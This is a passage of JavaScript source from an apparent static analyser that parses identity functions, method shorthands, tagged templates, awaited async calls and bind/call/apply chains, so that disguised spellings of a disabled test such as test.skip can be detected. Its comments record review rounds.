          : isAtom(part.text)
            ? 'atom:' + part.text.trim()
                .replace(/\s+/g, '')
            : null;
      if (key !== null && seen.has(key)) {
        extras.push(part);
      } else {
        if (key !== null) seen.add(key);
        kept.push(part);
      }
    }
    return { parts: kept, extras };
  };
  // A function/arrow whose body is one return (or,
  // for a generator, yields) — the literal identity
  // function. A statement that is not inert refuses:
  // which value comes back is then dataflow, inside
  // the documented bound. Round-29 متوسط: an async
  // identity parses with its async mark kept, so
  // the one call reader below can refuse its
  // unawaited call (a Promise, not the value) and
  // unwrap the awaited one, instead of every
  // spelling re-deciding async for itself.
  // Round-31 متوسط: simple parameters beside the
  // parameterless spelling — a tagged template
  // ((s, ...v) => test)`x`, Promise.try((x) => test),
  // a method m(x) { return test; } — read by this
  // same reader, but only while no parameter (or
  // the function's own name, or `arguments`) is
  // referenced by the returned value or an extra:
  // ((x) => x)(foo) and ((test) => test)`x` return
  // the argument, not the literal, and stay the
  // documented parameter bound. A default or
  // destructuring parameter refuses likewise.
  const splitStatements = (body, base) => {
    const statements = [];
    let depth = 0;
    let start = 0;
    for (let i = 0; i < body.length; i++) {
      const c = body[i];
      if (c === '(' || c === '[' || c === '{') depth++;
      else if (c === ')' || c === ']' || c === '}') {
        depth--;
      } else if (c === ';' && depth === 0) {
        statements.push({ text: body.slice(start, i),
          at: base + start });
        start = i + 1;
      }
    }
    statements.push({ text: body.slice(start),
      at: base + start });
    return statements.filter((s) => s.text.trim() !== '');
  };
  const parseIdentityFunction = (inside, insideAt) => {
    let trimmed = inside.trim();
    const lead = inside.length -
      inside.trimStart().length;
    let baseAt = insideAt + lead;
    // Round-33 متوسط: grouping parens around the
    // literal function ((() => test),
    // ((async () => test))) are the same function.
    while (trimmed[0] === '(' &&
        isWholeWrapped(trimmed)) {
      const inner = trimmed.slice(1, -1);
      baseAt += 1 + (inner.length -
        inner.trimStart().length);
      trimmed = inner.trim();
    }
    // async () => … / async function … only: a bare
    // async is an identifier (async => test is an
    // arrow whose parameter is named async), and an
    // async generator's call is an async iterator,
    // never the awaited value.
    let isAsync = false;
    const asyncHead =
      /^async(?![\w$])\s+(?=(?:\([^)]*\)\s*=>|[A-Za-z_$][\w$]*\s*=>|function(?![\w$*])))/
        .exec(trimmed) ||
      /^async(?=\s*\([^)]*\)\s*=>)/.exec(trimmed);
    if (asyncHead) {
      isAsync = true;
      trimmed = trimmed.slice(asyncHead[0].length);
      baseAt += asyncHead[0].length;
    } else if (/^async\b/.test(trimmed) &&
        !/^async\s*=>/.test(trimmed)) {
      return null;
    }
    // Simple parameter names, or null for a default/
    // destructuring list this reader does not model.
    const paramNames = (paramsText) => {
      if (paramsText.trim() === '') return [];
      if (!/^\s*(?:\.\.\.\s*)?[A-Za-z_$][\w$]*\s*(?:,\s*(?:\.\.\.\s*)?[A-Za-z_$][\w$]*\s*)*,?\s*$/
          .test(paramsText)) {
        return null;
      }
      const names = paramsText.split(',')
        .map((name) => name.trim()
          .replace(/^\.\.\.\s*/, ''))
        .filter(Boolean);
      return names.some((name, i) =>
        paramsText.split(',')[i].trim()
          .startsWith('...') &&
        i !== names.length - 1) ? null : names;
    };
    const referencesBound = (parsed, names) => {
      if (!parsed) return true;
      const parts = parsed.kind === 'return'
        ? [parsed.value, ...parsed.extras]
        : [...parsed.yields, ...parsed.extras];
      // A spread reference (...v) is a reference
      // too: [...v][0] returns the interpolation,
      // not a literal, though the dot lookbehind
      // alone read it as a member name.
      return [...names, 'arguments'].some((name) =>
        parts.some((part) => new RegExp(
          '(?:^|[^\\w$.]|\\.\\.\\.)' +
          name.replace(/\$/g, '\\$') +
          '(?![\\w$])').test(part.text)));
    };
    const arrow =
      /^(?:\(([^)]*)\)|([A-Za-z_$][\w$]*))\s*=>\s*/
        .exec(trimmed);
    if (arrow) {
      const names = paramNames(
        arrow[1] !== undefined ? arrow[1] : arrow[2]);
      if (!names) return null;
      const body = {
        text: trimmed.slice(arrow[0].length),
        at: baseAt + arrow[0].length
      };
      const bodyTrimmed = body.text.trim();
      if (bodyTrimmed[0] === '{' &&
          isWholeWrapped(bodyTrimmed)) {
        const bodyLead = body.text.length -
          body.text.trimStart().length;
        const parsed = parseIdentityFunction(
          'function() ' + bodyTrimmed,
          body.at + bodyLead - 'function() '.length);
        if (referencesBound(parsed, names)) {
          return null;
        }
        if (parsed && isAsync) parsed.async = true;
        return parsed;
      }
      const parsed = { kind: 'return', value: body,
        extras: [], async: isAsync };
      return referencesBound(parsed, names)
        ? null : parsed;
    }
    const fn =
      /^function\s*(\*)?\s*([A-Za-z_$][\w$]*)?\s*\(([^)]*)\)\s*\{/
        .exec(trimmed);
    if (!fn || !trimmed.endsWith('}')) return null;
    const fnNames = paramNames(fn[3]);
    if (!fnNames) return null;
    const boundNames = fn[2]
      ? [...fnNames, fn[2]] : fnNames;
    const bodyText = trimmed.slice(fn[0].length, -1);
    const bodyAt = baseAt + fn[0].length;
    const statements = splitStatements(bodyText, bodyAt);
    const extras = [];
    if (fn[1]) {
      const yields = [];
      for (const statement of statements) {
        const yieldStar =
          /^\s*yield\s*\*\s*/.exec(statement.text);
        const yieldOne =
          /^\s*yield(?![\w$*])\s*/.exec(statement.text);
        if (yieldStar) {
          const iterable = literalIterableParts({
            text: statement.text.slice(yieldStar[0].length),
            at: statement.at + yieldStar[0].length
          }, 0);
          if (!iterable) return null;
          yields.push(...iterable.parts);
          extras.push(...iterable.extras);
        } else if (yieldOne) {
          yields.push({
            text: statement.text.slice(yieldOne[0].length),
            at: statement.at + yieldOne[0].length
          });
        } else if (/^\s*return(?![\w$])/.test(
            statement.text)) {
          break;
        } else if (isInertExpr(statement)) {
          extras.push(statement);
        } else {
          return null;
        }
      }
      const parsed = { kind: 'generator', yields,
        extras };
      return referencesBound(parsed, boundNames)
        ? null : parsed;
    }
    let value = null;
    for (const statement of statements) {
      const ret = /^\s*return(?![\w$])\s*/
        .exec(statement.text);
      if (ret) {
        value = {
          text: statement.text.slice(ret[0].length),
          at: statement.at + ret[0].length
        };
        break;
      }
      if (!isInertExpr(statement)) return null;
      extras.push(statement);
    }
    if (!value) return null;
    const parsed = { kind: 'return', value, extras,
      async: isAsync };
    return referencesBound(parsed, boundNames)
      ? null : parsed;
  };
  // Round-28 متوسط: a method-shorthand entry
  // (m(){return test;}, *m(){yield test;},
  // get m(){return test;}, 'm'(){…}, ['m'](){…}) —
  // the identity spelling beside the arrow/
  // function/getter values. Only a plain/generator/
  // getter method with no parameters whose body is
  // the literal identity above carries a parsed
  // value; a setter, a parameter list, or a body
  // that is no identity keeps its key known and
  // its value unread, exactly as before. A
  // computed key that is no literal string/number
  // is unknown (it could carry any key and
  // override a selection). Round-29 متوسط: the
  // same reader takes a private name (#m(){…},
  // reached only through a public wrapper below)
  // and an async method (parsed with its async
  // mark; the call reader refuses it unawaited),
  // and a quoted key whose blanked spelling was
  // trimmed away with the member's leading space
  // (class C{ 'm'(){…} }) is read back from the
  // source immediately before the parameter list,
  // as the offline/contracts method readers do.
  const quotedKeyBefore = (pos) => {
    if (!sourceText) return undefined;
    const before = sourceText.slice(
      Math.max(0, pos - 256), pos);
    const m =
      /(['"])((?:\\.|(?!\1)[^\\\n])*)\1\s*$/.exec(before);
    return m ? decodeJsEscapes(m[2]) : undefined;
  };
  const parseMethodShorthand = (entryText, entryAt,
      entryStartAt) => {
    let rest = entryText;
    let at = entryAt;
    let kind = 'method';
    const advance = (re) => {
      const m = re.exec(rest);
      if (!m) return null;
      rest = rest.slice(m[0].length);
      at += m[0].length;
      return m;
    };
    if (/^async(?![\w$])\s*(?:\*|[A-Za-z_$#\['"]|\d)/
        .test(rest) &&
        !/^async\s*\(/.test(rest)) {
      advance(/^async\s*/);
      kind = 'async';
    }
    let star = false;
    if (rest.startsWith('*')) {
      star = true;
      if (kind === 'method') kind = 'generator';
      advance(/^\*\s*/);
    }
    if (kind === 'method' &&
        /^(?:get|set)(?![\w$])\s+(?:[A-Za-z_$#\['"]|\d)/
          .test(rest)) {
      kind = advance(/^(get|set)\s+/)[1];
    }
    // async/get/set with a string-literal key: the
    // key is blanked to spaces, so the keyword is
    // followed by '(' in the stripped text and by
    // a quote in the source (async 'm'(){…} is no
    // method named async).
    if (kind === 'method' && sourceText &&
        entryStartAt !== undefined) {
      const keyword =
        /^(async|get|set)(?![\w$])\s+\(/.exec(rest);
      if (keyword &&
          literalBodies(sourceText.slice(
            entryStartAt,
            at + keyword[0].length)).length > 0) {
        kind = keyword[1];
        advance(/^(?:async|get|set)\s+/);
      }
    }
    // Space left where a blanked quoted key stood
    // (static 'm'(){…}, async 'm'(){…} after the
    // keyword advance): the key is read back from
    // the source before the parameter list below.
    advance(/^\s*/);
    let key;
    const ident = advance(/^#?[A-Za-z_$][\w$]*/);
    if (ident) {
      key = ident[0];
    } else {
      const numeric = advance(/^\d+(?:\.\d+)?/);
      if (numeric) {
        key = String(Number(numeric[0]));
      } else if (rest.startsWith('[')) {
        const close = rest.indexOf(']');
        if (close === -1) return null;
        const inner = rest.slice(1, close);
        const scalar = literalScalar({
          text: inner, at: at + 1
        });
        if (scalar) {
          key = scalar.kind === 'bigint'
            ? String(BigInt(scalar.value))
            : String(scalar.value);
        }
        advance(/^\[[^\]]*\]\s*/);
      } else if (rest.startsWith('(')) {
        // A string-literal key, blanked to spaces
        // and trimmed away: read it from the source,
        // either inside the entry span (object form)
        // or immediately before the parameter list
        // (class form, whose member scan trimmed the
        // blanked name with the leading space).
        if (sourceText &&
            entryStartAt !== undefined) {
          key = literalBodies(sourceText.slice(
            entryStartAt,
            entryAt + entryText.length))[0];
        }
        if (key === undefined) key = quotedKeyBefore(at);
      } else {
        return null;
      }
    }
    if (!/^\s*\(/.test(rest)) return null;
    const params = /^\s*\(([^)]*)\)\s*\{/.exec(rest);
    let parsed = null;
    let paramIdentity = null;
    if (params && entryText.trimEnd().endsWith('}') &&
        (kind === 'method' || kind === 'generator' ||
         (kind === 'get' &&
          params[1].trim() === '') ||
         (kind === 'async' && !star))) {
      const braceAt = at + params[0].length - 1;
      const prefix = 'function' + (star ? '*' : '') +
        '(' + params[1] + ') ';
      parsed = parseIdentityFunction(
        prefix + text.slice(braceAt,
          entryAt + entryText.trimEnd().length),
        braceAt - prefix.length);
      if (parsed &&
          ((kind === 'generator') !==
           (parsed.kind === 'generator'))) {
        parsed = null;
      }
      if (parsed && kind === 'async') {
        parsed.async = true;
      }
      if (!parsed &&
          (kind === 'method' || kind === 'async')) {
        paramIdentity = identityParam({
          text: prefix + text.slice(braceAt,
            entryAt + entryText.trimEnd().length),
          at: braceAt - prefix.length });
        if (paramIdentity && kind === 'async') {
          paramIdentity.async = true;
        }
      }
    }
    const inert = Boolean(parsed) &&
      parsed.extras.every((extra) =>
        isInertExpr(extra)) &&
      (parsed.kind === 'return'
        ? isInertExpr(parsed.value)
        : parsed.yields.every((yielded) =>
            isInertExpr(yielded)));
    return { key, kind, parsed, paramIdentity,
      inert: inert || Boolean(paramIdentity) };
  };
  // Round-29 متوسط: whether the identity
  // expression starting at `start` is the operand
  // of an await immediately before it (grouping
  // parens of the literal itself aside):
  // (await ({async m(){…}}).m()).skip, await
  // new C().m(), await Array.fromAsync([test]).
  // An await anywhere else (a previous statement,
  // an enclosing call's other argument) is not
  // this expression's await.
  const awaitedBefore = (start) => {
    let i = start - 1;
    for (;;) {
      while (i >= 0 && /\s/.test(text[i])) i--;
      if (text[i] === '(') {
        i--;
        continue;
      }
      break;
    }
    if (i < 4 || text.slice(i - 4, i + 1) !== 'await') {
      return false;
    }
    const before = text[i - 5] || '';
    return !/[\w$.]/.test(before);
  };
  // The value a literal identity method call
  // evaluates to, and where the call (plus a
  // generator tail) ends: ({m(){return test;}}).m()
  // is test, ({*m(){yield test;}}).m().next().value
  // likewise. Round-29 متوسط: the one call reader
  // also takes the .bind(…).() chain (and its
  // .call/.apply kin, as offline/contracts read
  // them) on the literal method, and an async
  // identity only when awaited — and then only
  // when no member/call continuation binds to the
  // Promise itself (await CALL.skip() throws on
  // the Promise; (await CALL).skip is the awaited
  // value). Call arguments the unwrap blanks must
  // be inert. Round-31 متوسط: a tagged template
  // is the same call — ((s) => test)`x`,
  // ({m(s){return test;}}).m`x`, the .bind twin —
  // read here too (source pass only: the template
  // is blanked in the stripped text, and in the
  // decoded pass plain spaces before .skip are
  // indistinguishable from it). The picked end is
  // the template's end in the source, so an
  // awaited async tag expands over its grouping
  // parens exactly as an awaited async call does,
  // while the ungrouped await TAG.skip, whose
  // member binds to the Promise, still refuses
  // below. Interpolation expressions stay visible
  // as code in the stripped text (round 32): the
  // tag's returned value is the same whatever
  // they evaluate to, and a disabling expression
  // inside one is read by the scans directly.
  // Where a template literal starts after `pos`:
  // whitespace in the source, or whitespace in
  // the stripped text (a comment between tag and
  // template, blanked to spaces; the blank tail
  // of a spelled Array.prototype rewrite, whose
  // template still sits at its source offset).
  const templateStartAfter = (pos) => {
    if (!sourceText) return -1;
    let i = pos;
    for (;;) {
      while (i < sourceText.length &&
          /\s/.test(sourceText[i])) {
        i++;
      }
      if (sourceText.startsWith('/*', i)) {
        const close = sourceText.indexOf('*/', i + 2);
        if (close === -1) return -1;
        i = close + 2;
        continue;
      }
      if (sourceText.startsWith('//', i)) {
        while (i < sourceText.length &&
            !/[\n\r\u2028\u2029]/.test(sourceText[i])) {
          i++;
        }
        continue;
      }
      break;
    }
    if (sourceText[i] === '`') return i;
    let j = pos;
    while (j < text.length && /\s/.test(text[j])) {
      j++;
    }
    const tick = sourceText.indexOf('`', pos);
    return tick !== -1 && tick < j ? tick : -1;
  };
  const templateEndAfter = (pos) => {
    let i = templateStartAfter(pos);
    if (i === -1) return -1;
    const stack = [{ template: true }];
    i++;
    while (i < sourceText.length && stack.length) {
      const frame = stack[stack.length - 1];
      const ch = sourceText[i];
      if (frame.template) {
        if (ch === '\\') i += 2;
        else if (ch === '`') {
          stack.pop();
          i++;
        } else if (ch === '$' &&
            sourceText[i + 1] === '{') {
          stack.push({ depth: 1 });
          i += 2;
        } else i++;
        continue;
      }
      if (ch === "'" || ch === '"') {
        i++;
        while (i < sourceText.length &&
            sourceText[i] !== ch &&
            sourceText[i] !== '\n') {
          if (sourceText[i] === '\\') i++;
          i++;
        }
        i++;
      } else if (ch === '`') {
        stack.push({ template: true });
        i++;
      } else if (ch === '{') {
        frame.depth++;
        i++;
      } else if (ch === '}') {
        frame.depth--;
        if (frame.depth === 0) stack.pop();
        i++;
      } else i++;
    }
    return stack.length === 0 ? i : -1;
  };
  // Round-33 متوسط: the template at `pos` read as
  // the tag call it is — its end, and the
  // interpolation expressions as argument parts in
  // order (the stripped text keeps interpolation
  // code at the same offsets). Nested templates
  // and strings inside an interpolation are walked
  // exactly as templateEndAfter walks them; only
  // the top-level interpolations are arguments.
  const templateCallAfter = (pos) => {
    let i = templateStartAfter(pos);
    if (i === -1) return null;
    const start = i;
    const parts = [];
    const stack = [{ template: true }];
    i++;
    while (i < sourceText.length && stack.length) {
      const frame = stack[stack.length - 1];
      const ch = sourceText[i];
      if (frame.template) {
        if (ch === '\\') i += 2;
        else if (ch === '`') {
          stack.pop();
          i++;
        } else if (ch === '$' &&
            sourceText[i + 1] === '{') {
          stack.push({ depth: 1,
            partStart: stack.length === 1
              ? i + 2 : -1 });
          i += 2;
        } else i++;
        continue;
      }
      if (ch === "'" || ch === '"') {
        i++;
        while (i < sourceText.length &&
            sourceText[i] !== ch &&
            sourceText[i] !== '\n') {
          if (sourceText[i] === '\\') i++;
          i++;
        }
        i++;
      } else if (ch === '`') {
        stack.push({ template: true });
        i++;
      } else if (ch === '{') {
        frame.depth++;
        i++;
      } else if (ch === '}') {
        frame.depth--;
        if (frame.depth === 0) {
          if (frame.partStart >= 0) {
            parts.push({
              text: text.slice(frame.partStart, i),
              at: frame.partStart,
              templateArg: true });
          }
          stack.pop();
        }
        i++;
      } else i++;
    }
    return stack.length === 0
      ? { start, end: i, parts } : null;
  };
  const identityCallPicked = (cursor, parsed,
      matches, awaited) => {
    if (!parsed ||
        !parsed.extras.every((extra) =>
          isInertExpr(extra))) {
      return null;
    }
    if (parsed.async && !awaited) return null;
    let pos = cursor;
    let end = -1;
    let tagged = false;
    for (let layer = 0; layer < 5; layer++) {
      if (parsed.kind === 'return') {
        const templateEnd = templateEndAfter(pos);
        if (templateEnd !== -1) {
          end = templateEnd;
          tagged = true;
          break;
        }
      }
      const call = callArgsAfter(pos, matches);
      if (call) {
        if (!call.args.every((arg) =>
            isInertExpr(arg))) {
          return null;
        }
        end = call.end;
        break;
      }
      const member = memberNameAfter(pos, matches);
      if (!member ||
          !['bind', 'call', 'apply']
            .includes(member.name)) {
        return null;
      }
      const memberCall = callArgsAfter(member.end,
        matches);
      if (!memberCall ||
          !memberCall.args.every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      if (member.name !== 'bind') {
        end = memberCall.end;
        break;
      }
      pos = memberCall.end;
    }
    if (end === -1) return null;
    if (parsed.async) {
      const after = text.slice(end, end + 24);
      if (/^\s*(?:\?\.\s*(?:[A-Za-z_$[(]|\d)|\.\s*[A-Za-z_$]|\[|\()/
          .test(after) ||
          (sourceText &&
           /^\s*`/.test(sourceText.slice(end,
             end + 24)))) {
        return null;
      }
    }
    if (parsed.kind === 'return') {
      return { span: spanOfPart(parsed.value),
        end, async: Boolean(parsed.async), awaited,
        tagged };
    }
    return iteratorPartsPicked(end,
      parsed.yields, parsed.extras, matches, false);
  };
  // An awaited async identity spelled as a grouped
  // whole — (await CALL).skip — unwraps with its
  // grouping parens and the await itself blanked,
  // so the scans read test.skip exactly; left in
  // place, the closing paren would stand between
  // the value and the disabling member. A call
  // paren before the await (foo(await CALL).ok = …)
  // is no grouping: the value is foo's argument,
  // and expanding over it would invent the member
  // access on the value itself.
  const expandAwaitParens = (start, picked) => {
    if (!picked || !picked.async || !picked.awaited) {
      return { start, end: picked ? picked.end : start };
    }
    let i = start - 1;
    for (;;) {
      while (i >= 0 && /\s/.test(text[i])) i--;
      if (text[i] === '(') {
        i--;
        continue;
      }
      break;
    }
    if (i < 4 || text.slice(i - 4, i + 1) !== 'await') {
      return { start, end: picked.end };
    }
    let open = i - 5;
    while (open >= 0 && /\s/.test(text[open])) open--;
    if (text[open] !== '(') {
      return { start, end: picked.end };
    }
    const prev = prevInfo(open);
    if (prev.char === '.' || prev.char === ')' ||
        prev.char === ']' ||
        (prev.word && !PREV_ALLOW.has(prev.word))) {
      return { start, end: picked.end };
    }
    let close = picked.end;
    while (close < text.length &&
        /\s/.test(text[close])) {
      close++;
    }
    if (text[close] !== ')') {
      return { start, end: picked.end };
    }
    return { start: open, end: close + 1 };
  };
  const identityCallEdit = (start, cursor, parsed,
      matches, awaited, resolveReturn) => {
    let picked = identityCallPicked(cursor, parsed,
      matches, awaited);
    if (!picked) return null;
    if (resolveReturn && parsed.kind === 'return') {
      const inner = resolveReturn(parsed, awaited);
      if (inner) {
        if (inner.asyncPending && !awaited) {
          return null;
        }
        picked = { ...picked, span: inner.span,
          async: Boolean(picked.async) ||
            inner.asyncPending };
      }
    }
    const span = expandAwaitParens(start, picked);
    if (picked.span.start < span.start ||
        picked.span.end > span.end) {
      return spellValueEdit(span.start, span.end,
        picked.span);
    }
    return editKeeping(span.start, span.end,
      picked.span);
  };
  // The argument a parameter-identity call selects:
  // direct, .call(thisArg, …), .apply(thisArg,
  // [ … ]) with a literal array (spread included)
  // or array-like, and .bind(thisArg, …) layers
  // accumulating leading arguments before the call
  // that finally runs it — the .apply spelling
  // round 32 found passing, read with the same
  // precision as the other two: the thisArg and
  // every non-selected argument the unwrap blanks
  // must be inert, a missing argument selects
  // undefined (spelled 0, whose .skip throws), an
  // async identity only when awaited with no
  // member binding to its Promise. Round-33
  // متوسط: a tagged template is the same call
  // with its real argument list — the strings
  // array (a synthetic 0 here: selecting it
  // throws on .skip exactly as spelled) plus the
  // interpolations, after any bind-supplied
  // leading arguments — so a tag returning its
  // interpolation (((s, ...v) => v[0]) with the
  // test interpolation, ((s, v) => v), v[1] over
  // two interpolations, the method/static/bind/
  // awaited-async/getter kin) selects that
  // interpolation exactly as a direct call
  // selects its argument. A non-selected
  // interpolation is blanked by the unwrap in
  // this pass and read by the scans in the
  // decoded pass, where no template is unwrapped,
  // so it needs no inert check here (the same
  // reading identityCallPicked's tag already
  // uses); bound/call arguments still do.
  const identityParamCallPicked = (cursor, param,
      matches, awaited) => {
    if (!param || (param.async && !awaited)) {
      return null;
    }
    let pos = cursor;
    let bound = [];
    let effective = null;
    let end = -1;
    let tagged = false;
    // A spread literal argument list is the
    // argument list it spells, in the direct,
    // .call and .bind positions alike; a spread
    // this cannot expand refuses.
    const expandArgs = (args) => {
      if (!args.some((arg) =>
          /^\s*\.\.\./.test(arg.text))) {
        return args;
      }
      return expandParts(args, 0);
    };
    for (let layer = 0; layer < 6; layer++) {
      const template = templateCallAfter(pos);
      if (template) {
        effective = [...bound,
          { text: '0', at: template.start,
            replacementChar: '0', templateArg: true },
          ...template.parts];
        end = template.end;
        tagged = true;
        break;
      }
      const call = callArgsAfter(pos, matches);
      if (call) {
        const args = expandArgs(call.args);
        if (!args) return null;
        effective = [...bound, ...args];
        end = call.end;
        break;
      }
      const member = memberNameAfter(pos, matches);
      if (!member ||
          !['bind', 'call', 'apply']
            .includes(member.name)) {
        return null;
      }
      const memberCall = callArgsAfter(member.end,
        matches);
      if (!memberCall ||
          (memberCall.args.length > 0 &&
           !isInertExpr(memberCall.args[0]))) {
        return null;
      }
      if (member.name === 'bind') {
        const args = expandArgs(
          memberCall.args.slice(1));
        if (!args) return null;
        bound = [...bound, ...args];
        pos = memberCall.end;
        continue;
      }
      if (member.name === 'call') {
        const args = expandArgs(
          memberCall.args.slice(1));
        if (!args) return null;
        effective = [...bound, ...args];
        end = memberCall.end;
        break;
      }
      // apply: the argument list is the literal
      // array/array-like in second position, or
      // empty when it is absent/null/undefined.
      if (memberCall.args.length < 2) {
        effective = bound;
        end = memberCall.end;
        break;
      }
      const listArg = memberCall.args[1];
      if (!memberCall.args.slice(2).every((arg) =>
          isInertExpr(arg))) {
        return null;
      }
      const scalar = literalScalar(listArg);
      if (scalar && (scalar.kind === 'null' ||
          scalar.kind === 'undefined')) {
        effective = bound;
        end = memberCall.end;
        break;
      }
      const container = literalContainer(listArg);
      if (!container) return null;
      let parts = null;
      if (container.kind === 'array') {
        parts = expandParts(container.parts, 0);
      } else if (container.kind === 'object') {
        const entries = container.entries;
        if (entries.some((entry) => entry.unknown ||
            entry.key === undefined ||
            entry.keyInert === false)) {
          return null;
        }
        const byKey = new Map();
        for (const entry of entries) {
          byKey.set(entry.key, entry);
        }
        const lengthEntry = byKey.get('length');
        const length = lengthEntry &&
          lengthEntry.value
          ? literalInteger(lengthEntry.value,
              undefined)
          : undefined;
        if (length === undefined || length < 0 ||
            length > 64 ||
            entries.some((entry) =>
              entry.key !== 'length' &&
              !/^(0|[1-9]\d*)$/.test(entry.key) &&
              !entry.inert)) {
          return null;
        }
        parts = [];
        for (let k = 0; k < length; k++) {
          const entry = byKey.get(String(k));
          parts.push(entry && entry.value
            ? entry.value
            : { text: '0', at: listArg.at,
                replacementChar: '0' });
        }
        // Getter entries in the array-like are read
        // by apply; only a plain value entry (or a
        // method identity, whose function value is
        // the element) selects as spelled.
        if (entries.some((entry) =>
            /^(0|[1-9]\d*)$/.test(entry.key) &&
            Number(entry.key) < length &&
            entry.getter)) {
          return null;
        }
      }
      if (!parts) return null;
      effective = [...bound, ...parts];
      end = memberCall.end;
      break;
    }
    if (!effective || end === -1) return null;
    if (param.async) {
      const after = text.slice(end, end + 24);
      if (/^\s*(?:\?\.\s*(?:[A-Za-z_$[(]|\d)|\.\s*[A-Za-z_$]|\[|\()/
          .test(after) ||
          (sourceText &&
           /^\s*`/.test(sourceText.slice(end,
             end + 24)))) {
        return null;
      }
    }
    const selectedIndex = param.fromEnd
      ? effective.length - param.fromEnd
      : param.index;
    const selected = selectedIndex >= 0
      ? effective[selectedIndex] : undefined;
    if (!effective.every((arg, index) =>
        index === selectedIndex ||
        arg.templateArg ||
        isInertExpr(arg))) {
      return null;
    }
    if (!selected) {
      return { span: { start: end - 1, end,
          part: { text: '0', at: end - 1,
            replacementChar: '0' },
          replacements: [{ at: end - 1,
            char: '0' }] },
        end, async: Boolean(param.async), awaited,
        tagged };
    }
    if (isHole(selected)) return null;
    return { span: spanOfPart(selected), end,
      async: Boolean(param.async), awaited, tagged };
  };
  const identityParamCallEdit = (start, cursor,
      param, matches, awaited) => {
    const picked = identityParamCallPicked(cursor,
      param, matches, awaited);
    if (!picked) return null;
    const span = expandAwaitParens(start, picked);
    if (picked.span.start < span.start ||
        picked.span.end > span.end) {
      return spellValueEdit(span.start, span.end,
        picked.span);
    }
    return editKeeping(span.start, span.end,
      picked.span);
  };
  // Round-29 متوسط: an entry whose value is itself
  // a literal identity function ({m: () => test},
  // {m: async () => test}) is the same identity as
  // the method shorthand beside it, so its call /
  // bind / awaited call reads through the one
  // reader above; the value part stays for the
  // extraction paths that keep the function itself.
  const functionValueIdentity = (value, depth) => {
    if (!value || (depth || 0) > 4) return null;
    if (!/^\s*(?:async(?![\w$])|function(?![\w$*])|\([^)]*\)\s*=>|[A-Za-z_$][\w$]*\s*=>)/
        .test(value.text)) {
      // A literal container's member extracted as
      // the function itself — ({m(){return test;}}).m
      // handed to Promise.try/a mapper — read by
      // the same entry selection as a call on it.
      // An extracted alias through a variable stays
      // the documented dataflow bound.
      const trimmed = value.text.trim();
      const lead = value.text.length -
        value.text.trimStart().length;
      const baseAt = value.at + lead;
      let containerAt = 0;
      if (trimmed[0] === '(') containerAt = 1;
      while (containerAt < trimmed.length &&
          /\s/.test(trimmed[containerAt])) {
        containerAt++;
      }
      if (trimmed[containerAt] !== '{' &&
          trimmed[containerAt] !== '[') {
        return null;
      }
      let bracketDepth = 0;
      let close = -1;
      for (let i = containerAt; i < trimmed.length;
          i++) {
        const c = trimmed[i];
        if (c === '(' || c === '[' || c === '{') {
          bracketDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          bracketDepth--;
          if (bracketDepth === 0) {
            close = i;
            break;
          }
        }
      }
      if (close === -1) return null;
      let cursor = close + 1;
      if (trimmed[0] === '(') {
        while (cursor < trimmed.length &&
            /\s/.test(trimmed[cursor])) cursor++;
        if (trimmed[cursor] !== ')') return null;
        cursor++;
      }
      const member = memberNameAfter(
        baseAt + cursor, getMatches());
      if (!member ||
          member.end !== baseAt + trimmed.length) {
        return null;
      }
      const container = literalContainer({
        text: trimmed.slice(containerAt, close + 1),
        at: baseAt + containerAt
      });
      const read = container &&
        containerEntries(container, 0);
      if (!read) return null;
      let selected = null;
      let maybeOverridden = false;
      for (const entry of read.entries) {
        if (entry.unknown) {
          if (selected) maybeOverridden = true;
          continue;
        }
        if (entry.key === member.name) {
          selected = entry;
          maybeOverridden = false;
        }
      }
      if (!selected || maybeOverridden) return null;
      if (selected.methodIdentity) {
        return selected.methodIdentity;
      }
      return selected.value
        ? functionValueIdentity(selected.value,
            (depth || 0) + 1)
        : null;
    }
    const parsed = parseIdentityFunction(
      value.text, value.at);
    if (!parsed) return null;
    parsed.inert = parsed.extras.every((extra) =>
        isInertExpr(extra)) &&
      (parsed.kind === 'return'
        ? isInertExpr(parsed.value)
        : parsed.yields.every((yielded) =>
            isInertExpr(yielded)));
    return parsed;
  };
  // The elements a literal iterable yields, as
  // parts, plus evaluated extras that an unwrap
  // blanks (each must be inert), or null when the
  // operand is no literal iterable.
  const literalIterableParts = (part, depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = part.text.trim();
    const lead = part.text.length -
      part.text.trimStart().length;
    const baseAt = part.at + lead;
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return literalIterableParts({
        text: trimmed.slice(1, -1), at: baseAt + 1
      }, (depth || 0) + 1);
    }
    if (trimmed[0] === '[' && isWholeWrapped(trimmed)) {
      const elements = elementList(
        trimmed.slice(1, -1), baseAt + 1);
      const expanded = expandParts(elements,
        (depth || 0) + 1);
      return expanded
        ? { parts: expanded, extras: [] } : null;
    }
    const scalar = literalScalar(part);
    if (scalar && scalar.kind === 'string') {
      return { parts: [...scalar.value].map(() =>
        syntheticPart(baseAt)), extras: [] };
    }
    // new Set([…]) / new Map([[k, v], …]) as an
    // iterable of its elements / pairs.
    const ctor = /^new\s+(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?(Set|Map)(?![\w$])/
      .exec(trimmed);
    if (ctor) {
      if (!ctor[1] && isDeclaredName(ctor[2])) {
        return null;
      }
      const call = callArgsAfter(
        baseAt + ctor[0].length, getMatches());
      if (!call || call.end !== baseAt + trimmed.length) {
        // A member after the constructor call
        // (new Map(…).values()) is the iterator
        // form below, not the bare container.
      } else {
      const args = expandParts(call.args,
        (depth || 0) + 1) || call.args;
      if (args.length === 0) {
        return { parts: [], extras: [] };
      }
      const extras = args.slice(1);
      const argScalar = literalScalar(args[0]);
      if (argScalar && (argScalar.kind === 'null' ||
          argScalar.kind === 'undefined')) {
        return { parts: [], extras };
      }
      if (ctor[2] === 'Set') {
        const inner = literalIterableParts(args[0],
          (depth || 0) + 1);
        if (!inner) return null;
        const deduped = dedupSetParts(inner.parts);
        return { parts: deduped.parts,
          extras: [...extras, ...inner.extras,
            ...deduped.extras] };
      }
      const read = mapPairList(args[0]);
      if (!read) return null;
      return { parts: read.pairs.map((pair) =>
          pairPart(syntheticPart(baseAt), pair.value)),
        extras: [...extras, ...read.extras] };
      }
    }
    // Array.of(…) / Array.from(literal iterable).
    if (/^Array(?![\w$])/.test(trimmed)) {
      const member = memberNameAfter(baseAt + 5,
        getMatches());
      if (member &&
          (member.name === 'of' ||
           member.name === 'from')) {
